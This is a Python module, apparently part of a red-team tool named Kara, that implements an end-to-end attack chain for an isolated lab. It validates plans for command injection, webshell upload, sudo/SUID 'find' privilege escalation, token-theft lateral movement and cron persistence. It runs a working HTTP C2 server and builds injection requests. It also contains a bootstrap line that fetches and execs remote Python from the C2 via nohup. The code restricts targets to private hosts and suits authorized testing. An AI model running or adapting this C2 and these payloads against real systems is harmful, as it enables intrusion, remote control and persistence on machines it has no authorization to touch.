"""Kara redteam-lab：显式授权隔离靶场的真实利用与后渗透闭环。

仅用于用户创建的隔离实验室（`profile=redteam-lab`）。与默认 campaign 的只读/profile
边界分开：本模块提供 HTTP 命令注入拿到真实会话、sudo 提权、内网横向、C2 控制、
cron 持久化和后渗透采集/回滚。所有出站 exploit 请求仍由 Go 引擎 replay 发出；
Python 侧仅监听 C2，不直连外网。
"""
from __future__ import annotations

import base64
import hashlib
import ipaddress
import json
import os
import re
import secrets
import shlex
import socketserver
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, List, Optional
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from .campaign import Campaign, CampaignError, _atomic_write, _dumps
from .lab import _endpoint_key, _redact_secrets, _redacted_plan_bytes
from .probe import EngineProber

SCHEMA_PLAN = "kara.redteam-plan/v1"
PLAN_DATA_NATURE = "synthetic_lab"
PLAN_SOURCE = "kara-redteam-lab"
SCHEMA_RESULTS = "kara.redteam-results/v1"

PLAN_ID_RE = re.compile(r"^lab-[a-zA-Z0-9][a-zA-Z0-9._-]{2,63}$")
SESSION_RE = re.compile(r"^[a-zA-Z0-9][a-zA-Z0-9._-]{1,47}$")
HOST_RE = re.compile(r"^[a-zA-Z0-9][a-zA-Z0-9.-]{1,62}$")
ALLOWED_ROLES = frozenset({"user", "root"})
ALLOWED_C2_HOSTS = frozenset({
    "localhost", "host.docker.internal", "gateway.docker.internal",
    "host.containers.internal",
})


class RedteamError(CampaignError):
    """redteam-lab 约定或执行失败。"""


def _canonical_without_hash(doc: Dict[str, Any]) -> bytes:
    body = {k: v for k, v in doc.items() if k != "plan_sha256"}
    return (json.dumps(body, ensure_ascii=False, sort_keys=True,
                       separators=(",", ":"), allow_nan=False) + "\n").encode("utf-8")


def _valid_host(host: str, *, service: bool = False) -> bool:
    h = str(host or "").lower().rstrip(".")
    if not h:
        return False
    if h in ALLOWED_C2_HOSTS:
        return True
    try:
        ip = ipaddress.ip_address(h)
        return ip.is_loopback or ip.is_private
    except ValueError:
        if not service or "." in h or not HOST_RE.fullmatch(h):
            return False
        return h not in {"example", "invalid"}


def _http_lab_url(url: Any, *, service: bool = False) -> bool:
    if not isinstance(url, str):
        return False
    p = urlsplit(url)
    if p.scheme not in ("http", "https") or not p.hostname or p.username or p.password:
        return False
    return _valid_host(p.hostname, service=service)


def _is_bind_host(host: Any) -> bool:
    if not isinstance(host, str):
        return False
    h = host.strip().lower()
    if h in ("0.0.0.0", "::", "127.0.0.1", "::1", "localhost"):
        return True
    try:
        ip = ipaddress.ip_address(h)
        return ip.is_loopback or ip.is_private
    except ValueError:
        return False


def _require_mapping(doc: Dict[str, Any], key: str) -> Dict[str, Any]:
    val = doc.get(key)
    if not isinstance(val, dict):
        raise RedteamError(f"redteam plan {key} 必须是对象")
    return val


def _validate_plan_doc(doc: Dict[str, Any]) -> None:
    targets = doc.get("targets")
    if not isinstance(targets, list) or not targets:
        raise RedteamError("redteam plan targets 必须是非空数组")
    for t in targets:
        if not _http_lab_url(t):
            raise RedteamError(f"redteam plan 目标必须是隔离 HTTP(S) 地址：{t!r}")
    c2 = _require_mapping(doc, "c2")
    if not _is_bind_host(c2.get("bind_host", "127.0.0.1")):
        raise RedteamError("redteam plan c2.bind_host 非法")
    if not _valid_host(str(c2.get("callback_host") or "")):
        raise RedteamError("redteam plan c2.callback_host 必须是回环/私网/受控容器别名")
    port = c2.get("port", 0)
    if not isinstance(port, int) or not (0 <= port <= 65535):
        raise RedteamError("redteam plan c2.port 非法")
    agent_kind = str(c2.get("agent_kind") or "python")
    if agent_kind not in ("python", "go"):
        raise RedteamError("redteam plan c2.agent_kind 只支持 python/go")
    if agent_kind == "go":
        ap = c2.get("agent_path") or "/opt/kara-agent"
        if (not isinstance(ap, str) or not ap.startswith("/")
                or "\n" in ap or "\r" in ap):
            raise RedteamError("redteam plan c2.agent_path 必须是绝对路径")

    ia = _require_mapping(doc, "initial_access")
    ia_kind = ia.get("kind")
    if ia_kind not in ("http-command-injection", "http-file-upload"):
        raise RedteamError(
            "redteam plan initial_access.kind 只支持 http-command-injection/http-file-upload")
    target_endpoints = {_endpoint_key(t) for t in targets}
    sid = ia.get("session_id")
    if not isinstance(sid, str) or not SESSION_RE.fullmatch(sid):
        raise RedteamError("redteam plan initial_access.session_id 非法")
    if str(ia.get("session_role") or "user") not in ALLOWED_ROLES:
        raise RedteamError("redteam plan initial_access.session_role 非法")
    if not _http_lab_url(ia.get("url")):
        raise RedteamError("redteam plan initial_access.url 非法")
    if _endpoint_key(str(ia.get("url") or "")) not in target_endpoints:
        raise RedteamError("redteam plan initial_access.url 不在 targets")
    ia_headers = ia.get("headers", {})
    if not isinstance(ia_headers, dict):
        raise RedteamError("redteam plan initial_access.headers 必须是对象")
    for hk, hv in ia_headers.items():
        if (not isinstance(hk, str) or not re.fullmatch(r"[A-Za-z0-9-]{1,64}", hk)
                or not isinstance(hv, str) or "\n" in hv or "\r" in hv):
            raise RedteamError("redteam plan initial_access.headers 项非法")
    form_extra = ia.get("form_extra", {})
    if not isinstance(form_extra, dict):
        raise RedteamError("redteam plan initial_access.form_extra 必须是对象")
    for fk, fv in form_extra.items():
        if (not isinstance(fk, str) or not re.fullmatch(r"[A-Za-z0-9_.-]{1,64}", fk)
                or not isinstance(fv, str) or "\n" in fv or "\r" in fv):
            raise RedteamError(
                "redteam plan initial_access.form_extra 项必须是安全的字符串键值")
    if ia_kind == "http-command-injection":
        if str(ia.get("method") or "GET").upper() not in ("GET", "POST"):
            raise RedteamError("redteam plan initial_access.method 仅 GET/POST")
        method = str(ia.get("method") or "GET").upper()
        location = str(ia.get("location") or ("form" if method == "POST" else "query"))
        if location not in ("query", "form", "header"):
            raise RedteamError("redteam plan initial_access.location 只支持 query/form/header")
        if location == "header":
            hn = ia.get("header_name")
            if not isinstance(hn, str) or not re.fullmatch(r"[A-Za-z0-9-]{1,64}", hn):
                raise RedteamError("redteam plan initial_access.header_name 非法")
        else:
            if not isinstance(ia.get("param"), str) or not ia["param"].strip():
                raise RedteamError("redteam plan initial_access 缺 param")
        inject = ia.get("inject")
        if (not isinstance(inject, str) or "{command}" not in inject
                or "\n" in inject or "\r" in inject):
            raise RedteamError("redteam plan initial_access.inject 必须含 {command} 且无换行")
    else:
        if str(ia.get("method") or "POST").upper() != "POST":
            raise RedteamError("redteam plan http-file-upload 仅支持 POST")
        for key in ("file_field",):
            val = ia.get(key)
            if not isinstance(val, str) or not re.fullmatch(r"[A-Za-z0-9_.-]{1,64}", val):
                raise RedteamError(f"redteam plan initial_access.{key} 非法")
        filename = ia.get("filename")
        if not isinstance(filename, str) or not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9_.-]{0,95}", filename):
            raise RedteamError("redteam plan initial_access.filename 非法")
        content = ia.get("file_content")
        if (not isinstance(content, str) or not content or len(content) > 8192
                or "\x00" in content or "\n" in content or "\r" in content):
            raise RedteamError("redteam plan initial_access.file_content 非法")
        ctype = ia.get("file_content_type", "application/octet-stream")
        if not isinstance(ctype, str) or not re.fullmatch(r"[A-Za-z0-9.+-]+/[A-Za-z0-9.+-]+", ctype):
            raise RedteamError("redteam plan initial_access.file_content_type 非法")
        if not _http_lab_url(ia.get("shell_url")):
            raise RedteamError("redteam plan initial_access.shell_url 非法")
        if _endpoint_key(str(ia.get("shell_url") or "")) not in target_endpoints:
            raise RedteamError("redteam plan initial_access.shell_url 不在 targets")
        shell_method = str(ia.get("shell_method") or "GET").upper()
        if shell_method not in ("GET", "POST"):
            raise RedteamError("redteam plan initial_access.shell_method 仅 GET/POST")
        location = str(ia.get("command_location") or "query")
        if location not in ("query", "form") or (shell_method == "GET" and location != "query"):
            raise RedteamError("redteam plan initial_access.command_location 非法")
        if not isinstance(ia.get("command_param"), str) or not ia["command_param"].strip():
            raise RedteamError("redteam plan initial_access.command_param 非法")
        rp = ia.get("remote_path")
        if not isinstance(rp, str) or not rp.startswith("/") or "\n" in rp or "\r" in rp:
            raise RedteamError("redteam plan initial_access.remote_path 必须是绝对路径")

    pe = _require_mapping(doc, "privilege_escalation")
    if pe.get("kind") not in ("sudo-find", "sudo-argv", "suid-find", "suid-argv", "none"):
        raise RedteamError("redteam plan privilege_escalation.kind 非法")
    if pe.get("kind") != "none":
        for key in ("from_session", "to_session"):
            if not isinstance(pe.get(key), str) or not SESSION_RE.fullmatch(pe[key]):
                raise RedteamError(f"redteam plan privilege_escalation.{key} 非法")
    if pe.get("kind") in ("sudo-find", "sudo-argv", "suid-find", "suid-argv"):
        pe_kind = str(pe["kind"])
        key = "suid_bin" if pe_kind.startswith("suid") else "sudo_bin"
        sb = pe.get(key)
        if not isinstance(sb, str) or not sb.startswith("/") or "\n" in sb or "\r" in sb:
            raise RedteamError(f"redteam plan privilege_escalation.{key} 非法")
        if pe_kind.endswith("find"):
            if sb.rsplit("/", 1)[-1] != "find":
                raise RedteamError(f"redteam plan privilege_escalation 仅支持 {pe_kind} find")
        else:
            argv = pe.get("args")
            if (not isinstance(argv, list) or not argv
                    or any(not isinstance(a, str) or "\n" in a or "\r" in a
                           for a in argv)
                    or not any("{agent}" in a for a in argv)):
                raise RedteamError("redteam plan privilege_escalation.args 必须含 {agent}")
            if agent_kind != "go":
                raise RedteamError(f"redteam plan {pe_kind} 需要 c2.agent_kind=go")

    lm = _require_mapping(doc, "lateral_movement")
    if lm.get("kind") not in ("http-master-token", "none"):
        raise RedteamError("redteam plan lateral_movement.kind 只支持 http-master-token/none")
    if lm.get("kind") != "none":
        for key in ("from_session", "to_session"):
            if not isinstance(lm.get(key), str) or not SESSION_RE.fullmatch(lm[key]):
                raise RedteamError(f"redteam plan lateral_movement.{key} 非法")
        if str(lm.get("to_role") or "root") not in ALLOWED_ROLES:
            raise RedteamError("redteam plan lateral_movement.to_role 非法")
        if not _http_lab_url(lm.get("url"), service=True):
            raise RedteamError("redteam plan lateral_movement.url 非法")
        if not isinstance(lm.get("secret_path"), str) or not lm["secret_path"].startswith("/"):
            raise RedteamError("redteam plan lateral_movement.secret_path 必须是绝对路径")
        if not isinstance(lm.get("secret_key"), str) or not lm["secret_key"]:
            raise RedteamError("redteam plan lateral_movement.secret_key 非法")
        for key in ("token_param", "command_param"):
            if not isinstance(lm.get(key), str) or not lm[key].strip():
                raise RedteamError(f"redteam plan lateral_movement.{key} 非法")
        eh = lm.get("expected_host")
        if eh is not None and (not isinstance(eh, str) or not eh.strip()):
            raise RedteamError("redteam plan lateral_movement.expected_host 非法")

    per = _require_mapping(doc, "persistence")
    if per.get("kind") not in ("cron-beacon", "none"):
        raise RedteamError("redteam plan persistence.kind 只支持 cron-beacon/none")
    if per.get("kind") == "cron-beacon":
        sessions = per.get("sessions")
        if not isinstance(sessions, list) or not sessions:
            raise RedteamError("redteam plan persistence.sessions 必须非空")
        for sid2 in sessions:
            if not isinstance(sid2, str) or not SESSION_RE.fullmatch(sid2):
                raise RedteamError("redteam plan persistence.sessions 项非法")
        timeout = per.get("restart_timeout_seconds", 90)
        if not isinstance(timeout, int) or not (5 <= timeout <= 300):
            raise RedteamError("redteam plan persistence.restart_timeout_seconds 非法")

    collection = doc.get("collection")
    if not isinstance(collection, list) or not collection:
        raise RedteamError("redteam plan collection 必须是非空数组")
    for idx, item in enumerate(collection, 1):
        if not isinstance(item, dict):
            raise RedteamError(f"redteam plan collection 第 {idx} 项必须是对象")
        if not isinstance(item.get("name"), str) or not item["name"].strip():
            raise RedteamError(f"redteam plan collection 第 {idx} 项缺 name")
        if not isinstance(item.get("session"), str) or not SESSION_RE.fullmatch(item["session"]):
            raise RedteamError(f"redteam plan collection 第 {idx} 项 session 非法")
        if not isinstance(item.get("command"), str) or not item["command"].strip():
            raise RedteamError(f"redteam plan collection 第 {idx} 项缺 command")
    if not isinstance(doc.get("rollback", True), bool):
        raise RedteamError("redteam plan rollback 必须是布尔值")


def load_plan(path: str) -> Dict[str, Any]:
    """加载 redteam-lab 计划；拒绝符号链接、硬链接、坏 hash 与越界目标。"""
    p = os.path.abspath(os.path.expanduser(path))
    if os.path.islink(p) or not os.path.isfile(p):
        raise RedteamError(f"redteam plan 不是普通文件：{path}")
    st = os.lstat(p)
    if st.st_nlink > 1:
        raise RedteamError("redteam plan 拒绝硬链接别名")
    with open(p, "rb") as fh:
        raw = fh.read()
    try:
        doc = json.loads(raw.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError) as exc:
        raise RedteamError(f"redteam plan JSON 损坏：{exc}") from exc
    if not isinstance(doc, dict):
        raise RedteamError("redteam plan 顶层必须是对象")
    if doc.get("schema") != SCHEMA_PLAN:
        raise RedteamError(f"redteam plan schema 不符：{doc.get('schema')!r}")
    if doc.get("data_nature") != PLAN_DATA_NATURE:
        raise RedteamError("redteam plan data_nature 必须是 synthetic_lab")
    if doc.get("source") != PLAN_SOURCE:
        raise RedteamError("redteam plan source 不符")
    plan_id = doc.get("plan_id")
    if not isinstance(plan_id, str) or not PLAN_ID_RE.fullmatch(plan_id):
        raise RedteamError("redteam plan plan_id 非法")
    supplied = doc.get("plan_sha256")
    if not isinstance(supplied, str) or not re.fullmatch(r"[0-9a-f]{64}", supplied):
        raise RedteamError("redteam plan 缺少合法 plan_sha256")
    actual = hashlib.sha256(_canonical_without_hash(doc)).hexdigest()
    if supplied != actual:
        raise RedteamError("redteam plan plan_sha256 不匹配")
    _validate_plan_doc(doc)
    return {"path": p, "bytes": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
            "raw": raw, "doc": doc}


def seal_plan(doc: Dict[str, Any]) -> Dict[str, Any]:
    """返回带 canonical plan_sha256 的计划副本（用于生成已签名靶场计划）。"""
    out = json.loads(json.dumps(doc, ensure_ascii=False))
    out.pop("plan_sha256", None)
    out["plan_sha256"] = hashlib.sha256(_canonical_without_hash(out)).hexdigest()
    return out


def seal_plan_checked(doc: Dict[str, Any]) -> Dict[str, Any]:
    """校验 schema/scope/字段并返回带 canonical plan_sha256 的已签计划副本。"""
    if not isinstance(doc, dict):
        raise RedteamError("redteam plan 顶层必须是对象")
    body = json.loads(json.dumps(doc, ensure_ascii=False))
    body.pop("plan_sha256", None)
    if body.get("schema") != SCHEMA_PLAN:
        raise RedteamError(f"redteam plan schema 不符：{body.get('schema')!r}")
    if body.get("data_nature") != PLAN_DATA_NATURE:
        raise RedteamError("redteam plan data_nature 必须是 synthetic_lab")
    if body.get("source") != PLAN_SOURCE:
        raise RedteamError("redteam plan source 不符")
    plan_id = body.get("plan_id")
    if not isinstance(plan_id, str) or not PLAN_ID_RE.fullmatch(plan_id):
        raise RedteamError("redteam plan plan_id 非法")
    _validate_plan_doc(body)
    sealed = seal_plan(body)
    _validate_plan_doc(sealed)
    return sealed


def validate_plan_targets(plan: Dict[str, Any], campaign_targets: List[str]) -> None:
    allowed = {_endpoint_key(t) for t in campaign_targets}
    allowed.discard("")
    for target in plan["doc"].get("targets") or []:
        if _endpoint_key(target) not in allowed:
            raise RedteamError(f"redteam plan 目标不在 campaign scope：{target}")
    ia = plan["doc"].get("initial_access") or {}
    ia_url = str(ia.get("url") or "")
    if _endpoint_key(ia_url) not in allowed:
        raise RedteamError("redteam plan initial_access 不在 campaign scope")
    if ia.get("kind") == "http-file-upload":
        shell_url = str(ia.get("shell_url") or "")
        if _endpoint_key(shell_url) not in allowed:
            raise RedteamError("redteam plan initial_access.shell_url 不在 campaign scope")


def _redact_text(text: str, secrets_list: List[str]) -> str:
    out = str(text)
    for s in secrets_list:
        if s:
            out = out.replace(str(s), "<redacted>")
    return out


def _redact_obj(value: Any, secrets_list: List[str]) -> Any:
    if isinstance(value, dict):
        out = {}
        for k, v in value.items():
            name = str(k).lower()
            if name in ("token", "password", "secret", "authorization", "cookie"):
                out[k] = "<redacted>"
            else:
                out[k] = _redact_obj(v, secrets_list)
        return out
    if isinstance(value, list):
        return [_redact_obj(v, secrets_list) for v in value]
    if isinstance(value, str):
        return _redact_text(value, secrets_list)
    return value


# ------------------------------------------------------------------ C2 server


class _C2HTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, addr, handler, owner):
        self.owner = owner
        super().__init__(addr, handler)


class _C2Handler(BaseHTTPRequestHandler):
    server_version = "KaraRedteamC2/1.0"
    protocol_version = "HTTP/1.1"

    @property
    def owner(self) -> "RedteamC2":
        return self.server.owner  # type: ignore[attr-defined]

    def log_message(self, fmt: str, *args: Any) -> None:
        return

    def _token_ok(self) -> bool:
        got = str(self.headers.get("X-Kara-Token") or "")
        return secrets.compare_digest(got, self.owner.token)

    def _json(self, status: int, payload: Dict[str, Any]) -> None:
        raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self) -> None:
        parsed = urlsplit(self.path)
        path = parsed.path
        if path == "/health":
            self._json(200, {"ok": True})
            return
        if path.startswith("/bootstrap/"):
            parts = [quote("", safe="")]  # keep import usage harmless
            raw_parts = [p for p in path.split("/") if p]
            if len(raw_parts) != 4 or raw_parts[0] != "bootstrap":
                self._json(404, {"error": "not found"})
                return
            token, sid, role = raw_parts[1], raw_parts[2], raw_parts[3]
            if not secrets.compare_digest(token, self.owner.token):
                self._json(403, {"error": "forbidden"})
                return
            try:
                code = self.owner.bootstrap_code(sid, role)
            except RedteamError as exc:
                self._json(400, {"error": str(exc)})
                return
            raw = code.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/x-python; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
            return
        if path == "/api/poll":
            if not self._token_ok():
                self._json(403, {"error": "forbidden"})
                return
            q = dict(parse_qsl(parsed.query, keep_blank_values=True))
            task = self.owner.poll(q.get("session_id", ""), q.get("role", ""))
            self._json(200, {"task": task})
            return
        self._json(404, {"error": "not found"})

    def do_POST(self) -> None:
        if not self._token_ok():
            self._json(403, {"error": "forbidden"})
            return
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = -1
        if length < 0 or length > 2 * 1024 * 1024:
            self._json(413, {"error": "payload too large"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError, ValueError):
            self._json(400, {"error": "bad json"})
            return
        if not isinstance(payload, dict):
            self._json(400, {"error": "object required"})
            return
        path = urlsplit(self.path).path
        try:
            if path == "/api/register":
                self.owner.register(payload)
            elif path == "/api/result":
                self.owner.accept_result(payload)
            else:
                self._json(404, {"error": "not found"})
                return
        except RedteamError as exc:
            self._json(400, {"error": str(exc)})
            return
        self._json(200, {"ok": True})


class RedteamC2:
    """基于 HTTP 轮询的本地 C2：会话注册、任务队列、结果回传。"""

    def __init__(self, bind_host: str = "127.0.0.1", callback_host: str = "127.0.0.1",
                 port: int = 0, token: Optional[str] = None,
                 agent_source: Optional[str] = None,
                 agent_kind: str = "python", agent_path: str = "/opt/kara-agent") -> None:
        self.bind_host = bind_host
        self.callback_host = callback_host
        self._requested_port = int(port or 0)
        self.token = token or secrets.token_urlsafe(24)
        if agent_kind not in ("python", "go"):
            raise RedteamError("agent_kind 只支持 python/go")
        self.agent_kind = agent_kind
        self.agent_path = str(agent_path or "/opt/kara-agent")
        self.agent_source = agent_source or os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "redteam_agent.py")
        self._lock = threading.RLock()
        self._cond = threading.Condition(self._lock)
        self.sessions: Dict[str, Dict[str, Any]] = {}
        self._task_seq = 0
        self._server: Optional[_C2HTTPServer] = None
        self._thread: Optional[threading.Thread] = None
        self.port = self._requested_port

    @property
    def base_url(self) -> str:
        host = self.callback_host
        if ":" in host and not host.startswith("["):
            host = "[" + host + "]"
        return f"http://{host}:{self.port}"

    def start(self) -> "RedteamC2":
        self._server = _C2HTTPServer((self.bind_host, self._requested_port), _C2Handler, self)
        self.port = int(self._server.server_address[1])
        self._thread = threading.Thread(target=self._server.serve_forever, name="kara-c2",
                                        daemon=True)
        self._thread.start()
        return self

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None
        if self._thread is not None:
            self._thread.join(timeout=3)
            self._thread = None

    def _validate_session_id(self, sid: str) -> None:
        if not isinstance(sid, str) or not SESSION_RE.fullmatch(sid):
            raise RedteamError("非法 session_id")

    def bootstrap_url(self, session_id: str, role: str = "user") -> str:
        self._validate_session_id(session_id)
        if role not in ALLOWED_ROLES:
            raise RedteamError("非法 role")
        return f"{self.base_url}/bootstrap/{self.token}/{session_id}/{role}"

    def bootstrap_code(self, session_id: str, role: str = "user", *, pidfile: str = "") -> str:
        self._validate_session_id(session_id)
        if role not in ALLOWED_ROLES:
            raise RedteamError("非法 role")
        if self.agent_kind == "go":
            argv = [self.agent_path, "--base-url", self.base_url,
                    "--token", self.token, "--session-id", session_id, "--role", role]
            if pidfile:
                argv += ["--pidfile", str(pidfile)]
            return "#!/bin/sh\nexec " + " ".join(shlex.quote(a) for a in argv) + "\n"
        with open(self.agent_source, "r", encoding="utf-8") as fh:
            source = fh.read()
        config = {
            "base_url": self.base_url,
            "token": self.token,
            "session_id": session_id,
            "role": role,
            "pidfile": str(pidfile or ""),
            "poll_seconds": 0.25,
            "request_timeout": 5,
        }
        marker = "CONFIG = __KARA_AGENT_CONFIG__"
        if marker not in source:
            raise RedteamError("agent 模板缺少配置占位符")
        return source.replace(marker, "CONFIG = " + repr(config), 1)

    def register(self, payload: Dict[str, Any]) -> dict:
        sid = str(payload.get("session_id") or "")
        role = str(payload.get("role") or "user")
        self._validate_session_id(sid)
        if role not in ALLOWED_ROLES:
            raise RedteamError("非法 role")
        now = time.time()
        with self._cond:
            old = self.sessions.get(sid)
            generation = int(old.get("generation") or 0) + 1 if old else 1
            session = {
                "session_id": sid, "role": role,
                "host": str(payload.get("host") or ""),
                "user": str(payload.get("user") or ""),
                "uid": int(payload.get("uid") or 0),
                "pid": int(payload.get("pid") or 0),
                "ppid": int(payload.get("ppid") or 0),
                "platform": str(payload.get("platform") or ""),
                "registered_at": now, "last_seen": now,
                "generation": generation, "queue": [], "results": {}, "running": False,
            }
            self.sessions[sid] = session
            self._cond.notify_all()
            return dict(session)

    def poll(self, session_id: str, role: str = "") -> Optional[Dict[str, Any]]:
        with self._cond:
            sess = self.sessions.get(session_id)
            if not sess or (role and sess["role"] != role):
                return None
            sess["last_seen"] = time.time()
            if sess["queue"]:
                task = sess["queue"].pop(0)
                sess["running"] = True
                return task
            return None

    def accept_result(self, payload: Dict[str, Any]) -> None:
        sid = str(payload.get("session_id") or "")
        tid = str(payload.get("task_id") or "")
        with self._cond:
            sess = self.sessions.get(sid)
            if not sess or not tid:
                return
            sess["last_seen"] = time.time()
            sess["running"] = False
            sess["results"][tid] = payload
            self._cond.notify_all()

    def _make_task(self, sid: str, op: str, args: Dict[str, Any], timeout: float) -> Dict[str, Any]:
        with self._cond:
            sess = self.sessions.get(sid)
            if not sess:
                raise RedteamError(f"C2 会话不存在：{sid}")
            self._task_seq += 1
            task = {"task_id": f"t-{self._task_seq:06d}", "op": op,
                    "args": args, "timeout": max(1, int(timeout or 15))}
            sess["queue"].append(task)
            return dict(task)

    def _wait_result(self, sid: str, task_id: str, timeout: float) -> Dict[str, Any]:
        deadline = time.monotonic() + max(0.1, timeout)
        with self._cond:
            while time.monotonic() < deadline:
                sess = self.sessions.get(sid)
                if not sess:
                    break
                if task_id in sess["results"]:
                    return sess["results"].pop(task_id)
                remain = deadline - time.monotonic()
                if remain <= 0:
                    break
                self._cond.wait(remain)
            # remove queued task if it never started
            sess = self.sessions.get(sid)
            if sess:
                sess["queue"] = [t for t in sess["queue"] if t.get("task_id") != task_id]
        raise TimeoutError(f"C2 任务超时：{sid} {task_id}")

    @staticmethod
    def _decode_result(raw: Dict[str, Any]) -> Dict[str, Any]:
        def dec(key: str) -> str:
            try:
                return base64.b64decode(str(raw.get(key) or "")).decode("utf-8", "replace")
            except Exception:  # noqa: BLE001
                return ""
        return {
            "ok": bool(raw.get("ok")), "stdout": dec("stdout_b64"),
            "stderr": dec("stderr_b64"), "rc": int(raw.get("rc") or 0),
            "error": str(raw.get("error") or ""), "timed_out": False,
        }

    def _run_task(self, sid: str, op: str, args: Dict[str, Any], timeout: float) -> Dict[str, Any]:
        task = self._make_task(sid, op, args, timeout)
        try:
            raw = self._wait_result(sid, task["task_id"], timeout + 3)
        except TimeoutError:
            return {"ok": False, "stdout": "", "stderr": "", "rc": 124,
                    "error": "timeout", "timed_out": True}
        return self._decode_result(raw)

    def run(self, sid: str, command: str, timeout: float = 15) -> Dict[str, Any]:
        return self._run_task(sid, "exec", {"command": command}, timeout)

    def upload(self, sid: str, path: str, data: Any, mode: Optional[int] = None,
               timeout: float = 10) -> Dict[str, Any]:
        if isinstance(data, str):
            data = data.encode("utf-8")
        args = {"path": path, "data_b64": base64.b64encode(data).decode("ascii")}
        if mode is not None:
            args["mode"] = int(mode)
        return self._run_task(sid, "upload", args, timeout)

    def read(self, sid: str, path: str, timeout: float = 10) -> Dict[str, Any]:
        res = self._run_task(sid, "read", {"path": path}, timeout)
        if res.get("ok"):
            res["data"] = base64.b64decode(res.get("stdout") or "")
        return res

    def http_post(self, sid: str, url: str, form: Dict[str, Any],
                  timeout: float = 15) -> Dict[str, Any]:
        return self._run_task(sid, "http-post",
                              {"url": url, "form": dict(form)}, timeout)

    def stop_session(self, sid: str, timeout: float = 5) -> Dict[str, Any]:
        return self._run_task(sid, "stop", {}, timeout)

    def wait_session(self, session_id: str, *, role: Optional[str] = None,
                     min_generation: int = 1, timeout: float = 10,
                     expected_host: Optional[str] = None) -> Dict[str, Any]:
        deadline = time.monotonic() + max(0.1, timeout)
        with self._cond:
            while True:
                sess = self.sessions.get(session_id)
                if (sess and sess.get("generation", 0) >= min_generation
                        and (role is None or sess.get("role") == role)
                        and (not expected_host or sess.get("host") == expected_host)):
                    return dict(sess)
                remain = deadline - time.monotonic()
                if remain <= 0:
                    raise TimeoutError(f"C2 会话未到达：{session_id} role={role}")
                self._cond.wait(remain)

    def snapshot_sessions(self) -> List[Dict[str, Any]]:
        with self._cond:
            return [{k: v for k, v in s.items()
                     if k not in ("queue", "results", "running")}
                    for s in self.sessions.values()]


# ------------------------------------------------------------------ execution


def _bootstrap_command(c2: RedteamC2, session_id: str, role: str) -> str:
    if getattr(c2, "agent_kind", "python") == "go":
        argv = [str(c2.agent_path), "--base-url", c2.base_url,
                "--token", c2.token, "--session-id", session_id, "--role", role]
        # Bash Shellshock/CGI executes before the shell imports a reliable PATH;
        # use the absolute nohup path so header-injected commands do not depend on PATH.
        return "/usr/bin/nohup " + " ".join(shlex.quote(a) for a in argv) + " >/dev/null 2>&1 &"
    url = c2.bootstrap_url(session_id, role)
    py = "import urllib.request;exec(urllib.request.urlopen(%r).read())" % url
    return "nohup python3 -c %s >/dev/null 2>&1 &" % shlex.quote(py)


def _req_for_injection(ia: Dict[str, Any], payload: str) -> Dict[str, Any]:
    method = str(ia.get("method") or "GET").upper()
    location = str(ia.get("location") or ("form" if method == "POST" else "query"))
    headers = {str(k): str(v) for k, v in (ia.get("headers") or {}).items()}
    if location == "header":
        headers[str(ia["header_name"])] = payload
        req: Dict[str, Any] = {"url": str(ia["url"]), "method": method}
        if headers:
            req["headers"] = headers
        return req
    param = str(ia["param"])
    if location == "query":
        p = urlsplit(str(ia["url"]))
        pairs = [(k, v) for k, v in parse_qsl(p.query, keep_blank_values=True)
                 if k != param]
        pairs.append((param, payload))
        url = urlunsplit((p.scheme, p.netloc, p.path, urlencode(pairs), ""))
        req = {"url": url, "method": method}
        if headers:
            req["headers"] = headers
        return req
    if location == "form":
        extra = ia.get("form_extra") or {}
        pairs = [(str(k), str(v)) for k, v in extra.items() if str(k) != param]
        pairs.append((param, payload))
        headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        return {"url": str(ia["url"]), "method": "POST", "headers": headers,
                "body": urlencode(pairs)}
    raise RedteamError("unsupported injection location")


def _multipart_body(ia: Dict[str, Any]) -> tuple[str, str]:
    boundary = "----KaraBoundary" + secrets.token_hex(12)
    parts: List[str] = []
    for key, value in (ia.get("form_extra") or {}).items():
        parts.append(
            f'--{boundary}\r\nContent-Disposition: form-data; name="{key}"\r\n\r\n'
            f"{value}\r\n")
    parts.append(
        f'--{boundary}\r\nContent-Disposition: form-data; name="{ia["file_field"]}"; '
        f'filename="{ia["filename"]}"\r\n'
        f'Content-Type: {ia.get("file_content_type", "application/octet-stream")}\r\n\r\n'
        f'{ia["file_content"]}\r\n')
    parts.append(f"--{boundary}--\r\n")
    return "".join(parts), f"multipart/form-data; boundary={boundary}"


def _req_for_upload(ia: Dict[str, Any]) -> Dict[str, Any]:
    body, content_type = _multipart_body(ia)
    headers = {str(k): str(v) for k, v in (ia.get("headers") or {}).items()}
    headers["Content-Type"] = content_type
    return {"url": str(ia["url"]), "method": "POST", "headers": headers, "body": body}


def _req_for_shell(ia: Dict[str, Any], command: str) -> Dict[str, Any]:
    method = str(ia.get("shell_method") or "GET").upper()
    location = str(ia.get("command_location") or "query")
    headers = {str(k): str(v) for k, v in (ia.get("headers") or {}).items()}
    param = str(ia["command_param"])
    if location == "query":
        parsed = urlsplit(str(ia["shell_url"]))
        pairs = [(k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True)
                 if k != param]
        pairs.append((param, command))
        url = urlunsplit((parsed.scheme, parsed.netloc, parsed.path,
                          urlencode(pairs), ""))
        req: Dict[str, Any] = {"url": url, "method": method}
        if headers:
            req["headers"] = headers
        return req
    headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
